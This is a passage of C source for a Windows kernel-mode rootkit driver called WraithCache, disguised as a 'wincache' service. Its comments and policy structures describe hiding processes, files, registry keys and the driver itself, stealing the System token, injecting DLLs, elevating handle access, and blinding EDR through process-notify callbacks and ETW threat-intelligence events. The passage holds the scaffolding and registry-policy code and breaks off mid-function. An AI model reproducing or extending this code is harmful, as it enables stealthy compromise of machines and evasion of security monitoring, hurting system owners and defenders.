/*
 * WraithCache ring-0 component (WCRK-KM)
 * Kernel driver that gives WraithCache global (system-wide) tamper capability,
 * replacing the per-process hooks of the userland DLL.
 *
 * Policy lives in the registry (same value names as the userland part):
 *   HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters
 *     State          REG_DWORD   1 = active, 0 = passive
 *     DenyAccess     REG_DWORD   1 = deny open on hidden files
 *     HideImages     REG_MULTI_SZ process image names (trailing '*' = prefix)
 *     HidePaths      REG_MULTI_SZ file/dir paths (C:\... or relative)
 *     HideRegKeys    REG_MULTI_SZ registry key leaf names (glob)
 *     HideRegValues  REG_MULTI_SZ registry value names (glob)
 *
 * Components:
 *   - DKOM: unlink matching processes from ActiveProcessLinks (global hide)
 *   - ObRegisterCallbacks: strip terminate/write access on protected processes
 *   - CmRegisterCallbackEx: hide keys/values from enumeration and query
 *   - Minifilter: hide files/dirs from directory listings, deny open
 *   - Hide own driver from PsLoadedModuleList
 */

#include <fltKernel.h>
#include <ntimage.h>
#include <ntstrsafe.h>
#include <aux_klib.h>
#include <fwpmk.h>
#include <wdmsec.h>
#ifndef RPC_C_AUTHN_WINNT
#define RPC_C_AUTHN_WINNT 10
#endif

#define KM_PARAMS_KEY   L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\wincache_km\\Parameters"
#define KM_DEVICE_NAME  L"\\Device\\WincacheKm"
#define KM_SYMLINK_NAME L"\\DosDevices\\WincacheKm"
/* DACL for the control device (IoCreateDeviceSecure): LocalSystem and
   Administrators full access, nobody else any right.  P flag = protected,
   so the device's own ACL is the only one evaluated. */
#define KM_DEV_SDDL     L"D:P(A;;GA;;;SY)(A;;GA;;;BA)"

#define KM_MAX_ITEMS 32
#define KM_MAX_CCH   260
#define KM_MAX_PROC  64

/* Control IOCTLs.  Access field is FILE_WRITE_DATA (not FILE_ANY_ACCESS): the
   I/O manager then rejects DEVICE_CONTROL on a handle that was not opened for
   write, on top of the SDDL / dispatcher checks.  Tools open the device with
   GENERIC_READ|GENERIC_WRITE.  Numeric values: 0x22A004 .. 0x22A024. */
#define IOCTL_KM_STATUS   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_WRITE_DATA)
#define IOCTL_KM_RELOAD   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_WRITE_DATA)
#define IOCTL_KM_DUMP     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x803, METHOD_BUFFERED, FILE_WRITE_DATA)
#define IOCTL_KM_SET_OFF  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x804, METHOD_BUFFERED, FILE_WRITE_DATA)
#define IOCTL_KM_CID      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x805, METHOD_BUFFERED, FILE_WRITE_DATA)
#define IOCTL_KM_PPL      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x806, METHOD_BUFFERED, FILE_WRITE_DATA)
#define IOCTL_KM_AUX      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x807, METHOD_BUFFERED, FILE_WRITE_DATA)
#define IOCTL_KM_READ     CTL_CODE(FILE_DEVICE_UNKNOWN, 0x808, METHOD_BUFFERED, FILE_WRITE_DATA)
#define IOCTL_KM_HANDLE   CTL_CODE(FILE_DEVICE_UNKNOWN, 0x809, METHOD_BUFFERED, FILE_WRITE_DATA)

/* Not declared by the WDK headers we include */
extern PVOID PsLoadedModuleList;     /* address of the symbol; layout probed */
NTKERNELAPI PCHAR PsGetProcessImageFileName(PEPROCESS Process);
NTKERNELAPI POBJECT_TYPE ObGetObjectType(PVOID Object);

#ifndef IRP_MJ_OPERATION_END_OF_QUEUE
#define IRP_MJ_OPERATION_END_OF_QUEUE 0x80
#endif
#ifndef PROCESS_TERMINATE
#define PROCESS_TERMINATE        0x0001
#define PROCESS_CREATE_THREAD    0x0002
#define PROCESS_VM_OPERATION     0x0008
#define PROCESS_VM_WRITE         0x0020
#define PROCESS_SUSPEND_RESUME   0x0800
#define THREAD_TERMINATE         0x0001
#define THREAD_SUSPEND_RESUME    0x0002
#define THREAD_SET_INFORMATION   0x0020
#define THREAD_SET_CONTEXT       0x0010
#endif

/* Undocumented kernel module list entry (InLoadOrderLinks first) */
typedef struct _KLDR_ENTRY {
    LIST_ENTRY InLoadOrderLinks;              /* 0x00 */
    LIST_ENTRY InMemoryOrderLinks;            /* 0x10 */
    LIST_ENTRY InInitializationOrderLinks;    /* 0x20 */
    PVOID DllBase;                            /* 0x30 */
    PVOID EntryPoint;                         /* 0x38 */
    ULONG SizeOfImage;                        /* 0x40 */
    UNICODE_STRING FullDllName;               /* 0x48 */
    UNICODE_STRING BaseDllName;               /* 0x58 */
} KLDR_ENTRY, *PKLDR_ENTRY;

typedef struct _KM_LIST {
    ULONG count;
    WCHAR item[KM_MAX_ITEMS][KM_MAX_CCH];
} KM_LIST;

typedef struct _KM_POLICY {
    BOOLEAN enabled;
    BOOLEAN deny;
    BOOLEAN dkom;
    BOOLEAN ob;
    BOOLEAN strip;
    BOOLEAN cid;
    ULONG stripMask;
    KM_LIST images;
    KM_LIST paths;
    KM_LIST regKeys;
    KM_LIST regValues;
    ULONG commPid;
    ULONG commHandle;
    BOOLEAN wfp;
    ULONG wfpPort;
    KM_LIST wfpApps;
    BOOLEAN dev;        /* DevOn: expose the named control device (debug/scoreboard) */
    KM_LIST blockProcs;     /* BlockProcs: image names denied at process creation */
    KM_LIST blockImages;    /* BlockImages: kernel images denied at load (entry patched) */
    KM_LIST protectImages;  /* ProtectImages: images to mark as protected (PPL) */
    ULONG protectLevel;     /* ProtectLevel: _PS_PROTECTION byte to write (0 = off) */
    ULONG protectSig;       /* ProtectSig: SignatureLevel byte (0 = leave) */
    ULONG protectSec;       /* ProtectSec: SectionSignatureLevel byte (0 = leave) */
    KM_LIST stealImages;    /* StealImages: images whose process gets the System token */
    ULONG stealPid;         /* StealPid: explicit target pid (0 = off) */
    WCHAR injectDll[260];   /* InjectDll: REG_SZ path of the DLL to inject */
    ULONG injectTid;        /* InjectTid: explicit thread id (0 = pick by InjectImages) */
    KM_LIST injectImages;   /* InjectImages: target image names */
    ULONG elevPid;          /* ElevatePid: process whose handle table is edited */
    ULONG elevHandle;       /* ElevateHandle: handle value in that table */
    ULONG elevMask;         /* ElevateMask: access bits to OR (0 => 0x1FFFFFFF) */
    ULONG privPid;          /* PrivPid: process whose primary token gets boosted */
    ULONG privBits;         /* PrivBits: 1 privs, 2 integrity level, 4 token user (0 => 7) */
    BOOLEAN blind;          /* BlindOn: stop Ps* notify delivery (PspNotifyEnableMask = 0) */
    BOOLEAN selfProt;       /* SelfProtect: refuse unload + lock the service key */
    BOOLEAN etwTi;          /* EtwTiOn: null the ETW-TI provider handle (no kernel threat-int events) */
} KM_POLICY;

typedef struct _KM_STATUS {
    ULONG enabled;
    ULONG deny;
    ULONG linksOff;
    ULONG hiddenCount;
    ULONG policyLoaded;
    ULONG filterOn;
    ULONG regCallbackOn;
    ULONG objCbOn;
    ULONG cntEnumKey;
    ULONG cntEnumVal;
    ULONG cntQueryVal;
    ULONG lastErr;
    ULONG imgCount;
    ULONG pathCount;
    ULONG regKeyCount;
    ULONG regValCount;
    ULONG reloads;
    WCHAR img0[32];
    WCHAR path0[80];
    ULONG obStatus;
    ULONG hiddenPid;
    ULONG hiddenPid2;
    ULONG tWanted;
    ULONG tFound;
    ULONG cntBypass;
    ULONG inReg;
    ULONG tN;
    ULONG tW[12];
    ULONG tF[12];
    ULONG obCalls;
    ULONG obMatched;
    ULONG obStage;
    ULONG obLastPid;
    ULONG cidFound;
    ULONG cidThHid;
    ULONG commHooked;
    ULONG commCalls;
    ULONG commDbg;
    ULONG wfpOn;
    ULONG wfpErr;
    ULONG wfpFilters;
    ULONG wfpAppCount;
    ULONG devOn;
    ULONG blkProc;
    ULONG blkImg;
    ULONG pplCount;
    ULONG pplOff;
    ULONG tokCount;
    ULONG tokOff;
    ULONG injOk;
    ULONG injErr;
    ULONG injLdr;
    ULONG injKern;
    ULONG elevDone;
    ULONG elevOld;
    ULONG elevNew;
    ULONG privDone;
    ULONG privErr;
    ULONG blindOn;
    ULONG blindMask;
    ULONG blindErr;
    ULONG selfProt;
    ULONG selfDenies;
    ULONG etwOn;
    ULONG etwErr;
    ULONG etwEn;
    ULONGLONG etwVar;
    ULONGLONG etwEntry;
    ULONGLONG etwGuid;
    ULONGLONG etwHandle;
} KM_STATUS;

typedef struct _KM_CID_INFO {
    ULONG found;
    ULONG level;
    ULONG okSys;
    ULONG myPid;
    ULONG myEntryOk;
    ULONG thHid;
    ULONG saveN;
    ULONG err;
    ULONG64 table;
    ULONG64 myLo;
    ULONG64 myDecoded;
    ULONG64 myExpected;
    ULONG tries, cand, entry, dec, noHead;
    ULONG64 lastDec, lastExp;
    ULONG mods, lv0, lv1, lv2;
    ULONG64 scanBase, size0, size1;
    ULONG decNZ, var, nzN;
    ULONG64 nz0, nz1;
    ULONG64 decoy;
} KM_CID_INFO;

typedef struct _KM_DUMP_ITEM { ULONG pid; CHAR name[16]; } KM_DUMP_ITEM;
typedef struct _KM_DUMP { ULONG count; ULONG linksOff; KM_DUMP_ITEM items[200]; ULONG candCount; ULONG candOff[48]; ULONG candCounts[48];
    ULONG vGood; ULONG vBad; ULONG vReason; ULONG vBadPid; CHAR vBadName[16]; } KM_DUMP;

/* Double-buffered policy: readers (Ob / registry / minifilter callbacks run
   on arbitrary threads) must never see a half-copied 65 KB struct, which
   used to fault or spin when the worker swapped the policy every 250 ms. */
static KM_POLICY g_polBufs[2];
static volatile LONG g_polActive = 0;
#define KPOL (&g_polBufs[g_polActive & 1])
static KSPIN_LOCK g_polLock;
static LARGE_INTEGER g_regCookie;
static volatile LONG g_inRegCb = 0;
static volatile LONG g_cntEnumKey = 0, g_cntEnumVal = 0, g_cntQueryVal = 0;
static volatile LONG g_lastErr = 0;
static volatile LONG g_reloads = 0;
static volatile LONG g_tick = 0;
static volatile ULONG g_obStatus = 0;
static volatile ULONG g_tWanted = 0, g_tFound = 0, g_cntBypass = 0;
static volatile LONG g_obCalls = 0, g_obMatched = 0;
static volatile ULONG g_obStage = 0, g_obLastPid = 0;
static ULONG g_tW[12], g_tF[12];
static volatile ULONG g_tN = 0;
static volatile LONG g_polLoaded = 0;

static PFLT_FILTER g_filter = NULL;
static BOOLEAN g_filterOn = FALSE;
static BOOLEAN g_regCbOn = FALSE;
static BOOLEAN g_objCbOn = FALSE;
static PVOID g_objCbHandle = NULL;

static PDRIVER_OBJECT g_driver = NULL;
static PDEVICE_OBJECT g_device = NULL;
/* class GUID for IoCreateDeviceSecure only (never published as an interface) */
static const GUID g_kmDevClassGuid = { 0x7c9e1a10, 0x5b3e, 0x4b2d, { 0x9c, 0x11, 0x31, 0xa2, 0x67, 0x8e, 0x4d, 0x22 } };
static PLIST_ENTRY g_selfLdrLinks = NULL;
static KEVENT g_stopEvt;
static PETHREAD g_worker = NULL;
static HANDLE g_workerHandle = NULL;

/* Hidden process bookkeeping (DKOM) */
typedef struct _KM_HIDDEN_PROC {
    PEPROCESS proc;
    LIST_ENTRY* links;
    ULONG pid;
} KM_HIDDEN_PROC;

static KM_HIDDEN_PROC g_hidden[KM_MAX_PROC];
static ULONG g_hiddenCount = 0;
static ULONG g_apLinksOff = 0;

/* PspCidTable hiding: the CID handle table is what an ARK walks to find the
   processes/threads that were unlinked from ActiveProcessLinks. */
static PVOID g_cidTable = NULL;
static BOOLEAN g_cidTried = FALSE;
typedef struct _KM_CID_SAVE { ULONG_PTR entry; ULONG64 lo; ULONG pid; ULONG kind; } KM_CID_SAVE;
static KM_CID_SAVE g_cidSave[512];
static ULONG g_cidSaveN = 0;
static volatile ULONG g_cidErr = 0, g_cidThHid = 0;
static volatile ULONG g_cidTries = 0, g_cidCand = 0, g_cidEntry = 0, g_cidDec = 0;
static volatile ULONG64 g_cidLastDec = 0, g_cidLastExp = 0;
static PVOID g_cidDecoy = NULL;   /* benign object standing in for hidden slots */
static HANDLE g_cidDecoyH = NULL;
static volatile ULONG g_cidNoHead = 0, g_cidMods = 0;
static volatile ULONG64 g_cidScanBase = 0, g_cidSizes[4] = {0,0,0,0};
static volatile ULONG g_cidLvlCnt[4] = {0,0,0,0};
static volatile ULONG g_cidDecNZ = 0, g_cidVar = 0xFFFFFFFF;
static volatile ULONG64 g_cidNZ[8]; static volatile ULONG g_cidNZN = 0;
static BOOLEAN g_procNotifyOn = FALSE;
static BOOLEAN g_loadNotifyOn = FALSE;

/* BlindOn / SelfProtect state */
static volatile ULONG* g_maskPtr = NULL;
static ULONG g_maskOrig = 0;
static BOOLEAN g_blindApplied = FALSE;
static ULONG g_blindErr = 0;
static BOOLEAN g_selfApplied = FALSE;
static LONG g_selfDenies = 0;
static VOID KmDriverUnload(PDRIVER_OBJECT drv);

/* EtwTiOn state: the provider handle lives in ntoskrnl .data; callers read it
   through the global so nulling it turns every kernel threat-int event into a
   no-op (EtwWrite / EtwEventEnabled both reject a NULL handle). */
static const UCHAR g_tiGuid[16] = {
    0x7C, 0x89, 0xE1, 0xF4, 0x5D, 0xBB, 0x68, 0x56,
    0xF1, 0xD8, 0x04, 0x0F, 0x4D, 0x8D, 0xD3, 0x44
};
static PVOID* g_etwVar = NULL;
static PVOID g_etwOrig = NULL;
static BOOLEAN g_etwApplied = FALSE;
static ULONG g_etwErr = 0;
static ULONG g_etwEn = 0;
static ULONGLONG g_etwEntry = 0;
static ULONGLONG g_etwGuid = 0;
static LONG g_blkProcs = 0;
static LONG g_blkImages = 0;

typedef struct _KM_PPL { PEPROCESS proc; ULONG pid; UCHAR oldSig, oldSec, oldProt; } KM_PPL;
#define KM_MAX_PPL 16
static KM_PPL g_ppl[KM_MAX_PPL];
static ULONG g_pplN = 0;
static ULONG g_protOff = 0, g_sigOff = 0, g_secOff = 0;
static LONG g_pplApplied = 0;
static BOOLEAN g_auxOk = FALSE;

typedef struct _KM_TOK { PEPROCESS proc; ULONG pid; PVOID oldVal; PVOID newTok; } KM_TOK;
#define KM_MAX_TOK 16
static KM_TOK g_tok[KM_MAX_TOK];
static ULONG g_tokN = 0;
static ULONG g_tokOff = 0;
static ULONG g_objTableOff = 0;      /* EPROCESS.ObjectTable: 0x300 on 26100+ */
static ULONG g_elevDone = 0;         /* successful GrantedAccess swaps */
static ULONG g_elevOld = 0, g_elevNew = 0;
static ULONG g_elevLastPid = 0, g_elevLastHandle = 0;
static ULONG g_privDone = 0, g_privErr = 0, g_privLastPid = 0;
static LONG g_tokApplied = 0;

static PVOID g_ldrLoadDll = NULL;
static LONG g_injOk = 0, g_injErr = 0, g_injKern = 0;
static ULONG g_injDone[16];
static ULONG g_injDoneN = 0;

static PLIST_ENTRY KmLoadedModuleHead(VOID);



/* Per-thread re-entrancy guard: nested Zw calls issued by our own code must
   not be filtered (they would recurse), but a global flag would also let
   other threads' registry operations slip through during the window. */
#define KM_BYPASS_SLOTS 16
typedef struct _KM_BYPASS_SLOT { ULONG_PTR tid; LONG depth; } KM_BYPASS_SLOT;
static KM_BYPASS_SLOT g_bypass[KM_BYPASS_SLOTS];
static KSPIN_LOCK g_bypassLock;

static VOID KmBypassEnter(VOID)
{
    ULONG_PTR tid = (ULONG_PTR)PsGetCurrentThreadId();
    KIRQL irql;
    KeAcquireSpinLock(&g_bypassLock, &irql);
    int freeSlot = -1;
    for (int i = 0; i < KM_BYPASS_SLOTS; i++) {
        if (g_bypass[i].depth > 0 && g_bypass[i].tid == tid) { g_bypass[i].depth++; KeReleaseSpinLock(&g_bypassLock, irql); return; }
        if (g_bypass[i].depth == 0 && freeSlot < 0) freeSlot = i;
    }
    if (freeSlot >= 0) { g_bypass[freeSlot].tid = tid; g_bypass[freeSlot].depth = 1; }
    KeReleaseSpinLock(&g_bypassLock, irql);
}

static VOID KmBypassLeave(VOID)
{
    ULONG_PTR tid = (ULONG_PTR)PsGetCurrentThreadId();
    KIRQL irql;
    KeAcquireSpinLock(&g_bypassLock, &irql);
    for (int i = 0; i < KM_BYPASS_SLOTS; i++) {
        if (g_bypass[i].depth > 0 && g_bypass[i].tid == tid) { g_bypass[i].depth--; break; }
    }
    KeReleaseSpinLock(&g_bypassLock, irql);
}

static BOOLEAN KmBypassActive(VOID)
{
    ULONG_PTR tid = (ULONG_PTR)PsGetCurrentThreadId();
    BOOLEAN act = FALSE;
    KIRQL irql;
    KeAcquireSpinLock(&g_bypassLock, &irql);
    for (int i = 0; i < KM_BYPASS_SLOTS; i++) {
        if (g_bypass[i].depth > 0 && g_bypass[i].tid == tid) { act = TRUE; break; }
    }
    KeReleaseSpinLock(&g_bypassLock, irql);
    return act;
}

/* Debug trace: persists stage numbers in Parameters\KmStep (survives bugcheck) */
static VOID KmTrace(ULONG step)
{
    UNICODE_STRING us;
    RtlInitUnicodeString(&us, KM_PARAMS_KEY);
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &us, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE h = NULL;
    KmBypassEnter();
    if (NT_SUCCESS(ZwOpenKey(&h, KEY_SET_VALUE, &oa))) {
        UNICODE_STRING vn;
        RtlInitUnicodeString(&vn, L"KmStep");
        ZwSetValueKey(h, &vn, 0, REG_DWORD, &step, sizeof(step));
        ZwFlushKey(h);
        ZwClose(h);
    }
    KmBypassLeave();
}

/* helpers */

static BOOLEAN KmEqI(PCWSTR a, PCWSTR b, SIZE_T n)
{
    for (SIZE_T i = 0; i < n; i++) {
        WCHAR x = a[i], y = b[i];
        if (x >= L'a' && x <= L'z') x = (WCHAR)(x - 32);
        if (y >= L'a' && y <= L'z') y = (WCHAR)(y - 32);
        if (x != y) return FALSE;
        if (x == 0) return TRUE;
    }
    return TRUE;
}

static BOOLEAN KmPatMatch(PCWSTR pat, PCWSTR name)
{
    if (!pat || !name || !*pat) return FALSE;
    SIZE_T n = wcslen(pat);
    if (n && pat[n - 1] == L'*') {
        return KmEqI(pat, name, n - 1);
    }
    return KmEqI(pat, name, n) && name[n] == 0;
}

static BOOLEAN KmListMatch(const KM_LIST* l, PCWSTR name)
{
    for (ULONG i = 0; i < l->count; i++) {
        if (KmPatMatch(l->item[i], name)) return TRUE;
    }
    return FALSE;
}

static BOOLEAN KmCopyUni(PUNICODE_STRING us, PWCHAR out, ULONG cch)
{
    if (!us || !us->Buffer || us->Length == 0) return FALSE;
    ULONG n = us->Length / sizeof(WCHAR);
    if (n >= cch) n = cch - 1;
    memcpy(out, us->Buffer, n * sizeof(WCHAR));
    out[n] = 0;
    return TRUE;
}

/* suffix/leaf match for full image paths: "notepad.exe" matches any directory,
   an entry with a separator is compared as a path suffix */
static BOOLEAN KmSuffixMatch(const KM_LIST* l, PCWSTR path)
{
    if (!path) return FALSE;
    SIZE_T nn = wcslen(path);
    for (ULONG i = 0; i < l->count; i++) {
        PCWSTR pat = l->item[i];
        SIZE_T pn = wcslen(pat);
        if (!pn || pn > nn) continue;
        if (wcschr(pat, L'\\')) {
            if (KmEqI(pat, path + (nn - pn), pn)) return TRUE;
        } else {
            PCWSTR leaf = path + nn;
            while (leaf > path && leaf[-1] != L'\\' && leaf[-1] != L'/') leaf--;
            if ((SIZE_T)(path + nn - leaf) == pn && KmEqI(pat, leaf, pn)) return TRUE;
        }
    }
    return FALSE;
}

static VOID KmStripDrive(PCWSTR in, PWCHAR out, ULONG cch)
{
    PCWSTR p = in;
    if (p[0] && p[1] == L':' && (p[2] == L'\\' || p[2] == L'/')) p += 2;
    ULONG o = 0;
    while (*p && o + 1 < cch) {
        out[o++] = (*p == L'/') ? L'\\' : *p;
        p++;
    }
    out[o] = 0;
    while (o > 0 && out[o - 1] == L'\\') out[--o] = 0;
}

static PCWSTR KmAfterVolume(PCWSTR nt)
{
    if (nt && _wcsnicmp(nt, L"\\Device\\", 8) == 0) {
        PCWSTR p = nt + 8;
        PCWSTR s = wcschr(p, L'\\');
        if (s) return s;
    }
    return nt;
}

static BOOLEAN KmPathUnder(PCWSTR base, PCWSTR path)
{
    SIZE_T n = wcslen(base);
    if (!n) return FALSE;
    if (!KmEqI(base, path, n)) return FALSE;
    return path[n] == 0 || path[n] == L'\\';
}

/* Does the relative path (no drive, leading backslash) hit a hidden path? */
static BOOLEAN KmPathHidden(PCWSTR rel)
{
    WCHAR cfg[KM_MAX_CCH];
    for (ULONG i = 0; i < KPOL->paths.count; i++) {
        KmStripDrive(KPOL->paths.item[i], cfg, KM_MAX_CCH);
        if (!cfg[0]) continue;
        if (KmPathUnder(cfg, rel)) return TRUE;
    }
    return FALSE;
}

static BOOLEAN KmPolicyEnabled(VOID)
{
    return g_polLoaded && KPOL->enabled;
}

/* policy */

static VOID KmListClear(KM_LIST* l) { l->count = 0; }

static VOID KmListAdd(KM_LIST* l, PCWSTR s, ULONG chars)
{
    if (!l || l->count >= KM_MAX_ITEMS || !chars) return;
    if (chars >= KM_MAX_CCH) chars = KM_MAX_CCH - 1;
    for (ULONG i = 0; i < chars; i++) l->item[l->count][i] = s[i];
    l->item[l->count][chars] = 0;
    l->count++;
}

static BOOLEAN KmReadDword(HANDLE key, PCWSTR name, ULONG* out)
{
    UCHAR buf[sizeof(KEY_VALUE_PARTIAL_INFORMATION) + sizeof(ULONG)];
    UNICODE_STRING us;
    RtlInitUnicodeString(&us, name);
    ULONG len = 0;
    NTSTATUS st = ZwQueryValueKey(key, &us, KeyValuePartialInformation, buf, sizeof(buf), &len);
    if (!NT_SUCCESS(st)) return FALSE;
    PKEY_VALUE_PARTIAL_INFORMATION kv = (PKEY_VALUE_PARTIAL_INFORMATION)buf;
    if (kv->Type != REG_DWORD || kv->DataLength < sizeof(ULONG)) return FALSE;
    *out = *(ULONG*)kv->Data;
    return TRUE;
}

static VOID KmReadMultiSz(HANDLE key, PCWSTR name, KM_LIST* list)
{
    KmListClear(list);
    UCHAR stackbuf[2048];
    UNICODE_STRING us;
    RtlInitUnicodeString(&us, name);
    ULONG len = 0;
    NTSTATUS st = ZwQueryValueKey(key, &us, KeyValuePartialInformation, stackbuf, sizeof(stackbuf), &len);
    PVOID dyn = NULL;
    PKEY_VALUE_PARTIAL_INFORMATION kv = (PKEY_VALUE_PARTIAL_INFORMATION)stackbuf;
    if (st == STATUS_BUFFER_OVERFLOW || st == STATUS_BUFFER_TOO_SMALL) {
        dyn = ExAllocatePool2(POOL_FLAG_PAGED, len, 'kmpl');
        if (!dyn) return;
        st = ZwQueryValueKey(key, &us, KeyValuePartialInformation, dyn, len, &len);
        kv = (PKEY_VALUE_PARTIAL_INFORMATION)dyn;
    }
    if (NT_SUCCESS(st) && (kv->Type == REG_MULTI_SZ || kv->Type == REG_SZ) && kv->DataLength >= sizeof(WCHAR)) {
        PWSTR p = (PWSTR)kv->Data;
        ULONG remaining = kv->DataLength / sizeof(WCHAR);
        while (remaining > 0 && *p) {
            ULONG clen = 0;
            while (clen < remaining && p[clen]) clen++;
            KmListAdd(list, p, clen);
            p += clen + 1;
            remaining -= (clen + 1);
            if (remaining == 0) break;
        }
    }
    if (dyn) ExFreePoolWithTag(dyn, 'kmpl');
}

static VOID KmLoadDefaults(KM_POLICY* p)
{
    KmListClear(&p->images);
    KmListClear(&p->paths);
    KmListClear(&p->regKeys);
    KmListClear(&p->regValues);
    KmListAdd(&p->images, L"wincache_*", 10);
    KmListAdd(&p->regKeys, L"wincache_*", 10);
    KmListAdd(&p->regValues, L"wincache_*", 10);
    KmListAdd(&p->paths, L"C:\\ProgramData\\WinCache", 22);
    p->enabled = TRUE;
    p->deny = TRUE;
    p->dkom = TRUE;
    p->ob = TRUE;
    p->strip = TRUE;
    p->cid = TRUE;
    p->stripMask = PROCESS_TERMINATE | PROCESS_SUSPEND_RESUME;
    p->dev = FALSE;
}

/* single REG_SZ / first string of a REG_MULTI_SZ into a WCHAR buffer */
static BOOLEAN KmReadSz(HANDLE key, PCWSTR name, PWCHAR out, ULONG cch)
{
    UCHAR stackbuf[1024];
    UNICODE_STRING us;
    RtlInitUnicodeString(&us, name);
    ULONG len = 0;
    NTSTATUS st = ZwQueryValueKey(key, &us, KeyValuePartialInformation, stackbuf, sizeof(stackbuf), &len);
    PVOID dyn = NULL;
    PKEY_VALUE_PARTIAL_INFORMATION kv = (PKEY_VALUE_PARTIAL_INFORMATION)stackbuf;
    if (st == STATUS_BUFFER_OVERFLOW || st == STATUS_BUFFER_TOO_SMALL) {
        dyn = ExAllocatePool2(POOL_FLAG_PAGED, len, 'kmsz');
        if (!dyn) return FALSE;
        st = ZwQueryValueKey(key, &us, KeyValuePartialInformation, dyn, len, &len);
        kv = (PKEY_VALUE_PARTIAL_INFORMATION)dyn;
    }
    BOOLEAN ok = FALSE;
    if (NT_SUCCESS(st) && (kv->Type == REG_SZ || kv->Type == REG_MULTI_SZ) && kv->DataLength >= sizeof(WCHAR)) {
        PWSTR p = (PWSTR)kv->Data;
        ULONG n = kv->DataLength / sizeof(WCHAR), i = 0;
        while (i + 1 < n && i + 1 < cch && p[i]) { out[i] = p[i]; i++; }
        out[i] = 0;
        ok = (i > 0);
    }
    if (dyn) ExFreePoolWithTag(dyn, 'kmsz');
    return ok;
}

static VOID KmReloadPolicy(VOID)
{
    /* KM_POLICY is ~65 KB: never put it on the kernel stack (24 KB limit) */
    KM_POLICY* tmp = (KM_POLICY*)ExAllocatePool2(POOL_FLAG_PAGED, sizeof(KM_POLICY), 'kmtp');
    if (!tmp) return;
    RtlZeroMemory(tmp, sizeof(*tmp));

    UNICODE_STRING us;
    RtlInitUnicodeString(&us, KM_PARAMS_KEY);
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &us, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE hKey = NULL;

    KmBypassEnter();
    NTSTATUS st = ZwOpenKey(&hKey, KEY_READ, &oa);
    if (NT_SUCCESS(st)) {
        ULONG v = 1;
        if (KmReadDword(hKey, L"State", &v)) tmp->enabled = (v != 0);
        else tmp->enabled = TRUE;
        if (KmReadDword(hKey, L"DenyAccess", &v)) tmp->deny = (v != 0);
        else tmp->deny = TRUE;
        if (KmReadDword(hKey, L"DkomOn", &v)) tmp->dkom = (v != 0);
        else tmp->dkom = TRUE;
        if (KmReadDword(hKey, L"CidOn", &v)) tmp->cid = (v != 0);
        else tmp->cid = TRUE;
        if (KmReadDword(hKey, L"ObOn", &v)) tmp->ob = (v != 0);
        else tmp->ob = TRUE;
        if (KmReadDword(hKey, L"StripOn", &v)) tmp->strip = (v != 0);
        else tmp->strip = TRUE;
        if (KmReadDword(hKey, L"WfpOn", &v)) tmp->wfp = (v != 0);
        if (KmReadDword(hKey, L"WfpPort", &v)) tmp->wfpPort = v;
        KmReadMultiSz(hKey, L"WfpApps", &tmp->wfpApps);
        if (KmReadDword(hKey, L"CommPid", &v)) tmp->commPid = v;
        if (KmReadDword(hKey, L"CommHandle", &v)) tmp->commHandle = v;
        if (KmReadDword(hKey, L"StripMask", &v)) tmp->stripMask = v;
        else tmp->stripMask = PROCESS_TERMINATE | PROCESS_SUSPEND_RESUME;
        if (KmReadDword(hKey, L"DevOn", &v)) tmp->dev = (v != 0);
        KmReadMultiSz(hKey, L"HideImages", &tmp->images);
        KmReadMultiSz(hKey, L"HidePaths", &tmp->paths);
        KmReadMultiSz(hKey, L"HideRegKeys", &tmp->regKeys);
        KmReadMultiSz(hKey, L"HideRegValues", &tmp->regValues);
        KmReadMultiSz(hKey, L"BlockProcs", &tmp->blockProcs);
        KmReadMultiSz(hKey, L"BlockImages", &tmp->blockImages);
        KmReadMultiSz(hKey, L"ProtectImages", &tmp->protectImages);
        if (KmReadDword(hKey, L"ProtectLevel", &v)) tmp->protectLevel = v;
        if (KmReadDword(hKey, L"ProtectSig", &v)) tmp->protectSig = v;
        if (KmReadDword(hKey, L"ProtectSec", &v)) tmp->protectSec = v;
        KmReadMultiSz(hKey, L"StealImages", &tmp->stealImages);
        if (KmReadDword(hKey, L"StealPid", &v)) tmp->stealPid = v;
        if (!KmReadSz(hKey, L"InjectDll", tmp->injectDll, 260)) tmp->injectDll[0] = 0;
        if (KmReadDword(hKey, L"InjectTid", &v)) tmp->injectTid = v;
        KmReadMultiSz(hKey, L"InjectImages", &tmp->injectImages);
        if (KmReadDword(hKey, L"ElevatePid", &v)) tmp->elevPid = v;
        if (KmReadDword(hKey, L"ElevateHandle", &v)) tmp->elevHandle = v;
        if (KmReadDword(hKey, L"ElevateMask", &v)) tmp->elevMask = v;
        if (KmReadDword(hKey, L"PrivPid", &v)) tmp->privPid = v;
        if (KmReadDword(hKey, L"PrivBits", &v)) tmp->privBits = v;
        if (KmReadDword(hKey, L"BlindOn", &v)) tmp->blind = (v != 0);
        if (KmReadDword(hKey, L"SelfProtect", &v)) tmp->selfProt = (v != 0);
        if (KmReadDword(hKey, L"EtwTiOn", &v)) tmp->etwTi = (v != 0);
        if (tmp->images.count == 0) KmListAdd(&tmp->images, L"wincache_*", 10);
        if (tmp->regKeys.count == 0) KmListAdd(&tmp->regKeys, L"wincache_*", 10);
        if (tmp->regValues.count == 0) KmListAdd(&tmp->regValues, L"wincache_*", 10);
        if (tmp->paths.count == 0) KmListAdd(&tmp->paths, L"C:\\ProgramData\\WinCache", 22);
        ZwClose(hKey);
        InterlockedExchange(&g_polLoaded, 1);
    } else {
        if (!g_polLoaded) {
            KmLoadDefaults(tmp);
            InterlockedExchange(&g_polLoaded, 1);
        } else {
            KmBypassLeave();
            ExFreePoolWithTag(tmp, 'kmtp');
            /* keep the tick running when there is no Parameters key (wcboot
               load path): g_tick drives the process-hiding debounce */
            InterlockedIncrement(&g_tick);
            return;
        }
    }
    KmBypassLeave();

    {
        LONG cur = g_polActive;
